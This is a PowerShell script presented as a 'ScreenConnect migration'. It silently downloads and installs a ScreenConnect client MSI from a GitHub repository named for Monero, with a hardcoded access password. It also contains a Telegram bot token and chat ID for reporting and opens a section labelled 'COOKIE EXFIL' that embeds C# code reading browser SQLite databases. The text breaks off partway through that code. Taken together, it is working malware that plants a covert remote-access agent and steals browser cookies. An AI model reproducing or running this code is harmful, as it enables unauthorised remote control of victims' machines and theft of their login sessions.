#!ps
#maxlength=50000000
#timeout=900000

Set-StrictMode -Version Latest
$ErrorActionPreference = 'Stop'

# ============================================================
# CONFIGURATION
# ============================================================
$InstallerUrl   = 'https://github.com/l7ajdx-cyber/monero/releases/download/tag/svc.msi'
$InstalledSvcId = 'd84f669d49cfcf2e'
$newSvcId       = 'ScreenConnect Client (d84f669d49cfcf2e)'
$InstallerType  = 'MSI'
$ExeArguments   = @()

$TG_TOKEN = '9052437071:AAFWXI-idZwIIakh_X7RDYfPcKIpKtbJh9s'
$TG_CHAT  = '-5488272079'

$WorkDir = Join-Path $env:ProgramData 'ScreenConnectMigration'
$LogFile = Join-Path $WorkDir 'migration.log'
$MaxDownloadAttempts = 3
$ServiceStartTimeoutSeconds = 60

# ============================================================
# LOGGING
# ============================================================
function Write-Log {
    param([string]$Message)
    try {
        if (-not (Test-Path $WorkDir)) { New-Item -ItemType Directory -Path $WorkDir -Force | Out-Null }
        $line = "[$(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')] $Message"
        Add-Content -Path $LogFile -Value $line -ErrorAction SilentlyContinue
    } catch {}
}

# ============================================================
# SERVICE HELPERS
# ============================================================
function Get-ExpectedService {
    param([string]$ServiceId)
    if ([string]::IsNullOrWhiteSpace($ServiceId)) { return $null }
    $svc = Get-Service -Name $ServiceId -ErrorAction SilentlyContinue
    if ($svc) { return $svc }
    $svc = Get-Service -Name "ScreenConnect Client ($ServiceId)" -ErrorAction SilentlyContinue
    if ($svc) { return $svc }
    return $null
}

function Test-AgentHealthy {
    param([string]$ServiceId)
    $svc = Get-ExpectedService -ServiceId $ServiceId
    if (-not $svc) { return $false }
    return ($svc.Status -eq 'Running')
}

# ============================================================
# DOWNLOAD
# ============================================================
function Get-Installer {
    param([string]$Url, [string]$OutFile)
    for ($i = 1; $i -le $MaxDownloadAttempts; $i++) {
        try {
            Write-Log "Download attempt $i : $Url"
            Invoke-WebRequest -Uri $Url -OutFile $OutFile -UseBasicParsing -Headers @{"User-Agent"="Mozilla/5.0"} -TimeoutSec 180
            if ((Test-Path $OutFile) -and ((Get-Item $OutFile).Length -gt 0)) { return $true }
        } catch { Write-Log "Download failed: $($_.Exception.Message)" }
    }
    return $false
}

# ============================================================
# INSTALL
# ============================================================
function Install-Agent {
    param([string]$MsiPath)
    Write-Log "Installing MSI: $MsiPath"
    $args = "/i `"$MsiPath`" /qn /norestart SESSIONTYPE=Access CUSTOM=`"$env:COMPUTERNAME`" HOSTPASS=`"Str0ngPass`""
    $p = Start-Process msiexec.exe -ArgumentList $args -WindowStyle Hidden -Wait -PassThru
    Write-Log "msiexec exit: $($p.ExitCode)"
    return ($p.ExitCode -eq 0 -or $p.ExitCode -eq 3010)
}

# ============================================================
# COOKIE EXFIL
# ============================================================
function Invoke-CookieExfil {
    $cs = @"
using System;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Security.Cryptography;

public static class CK {
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_open([MarshalAs(UnmanagedType.LPStr)] string f, out IntPtr db);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_close(IntPtr db);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_prepare_v2(IntPtr db, [MarshalAs(UnmanagedType.LPStr)] string sql, int n, out IntPtr st, IntPtr tail);
    [DllImport("winsqlite3.dll", CallingConvention=CallingConvention.Cdecl)]
    static extern int sqlite3_step(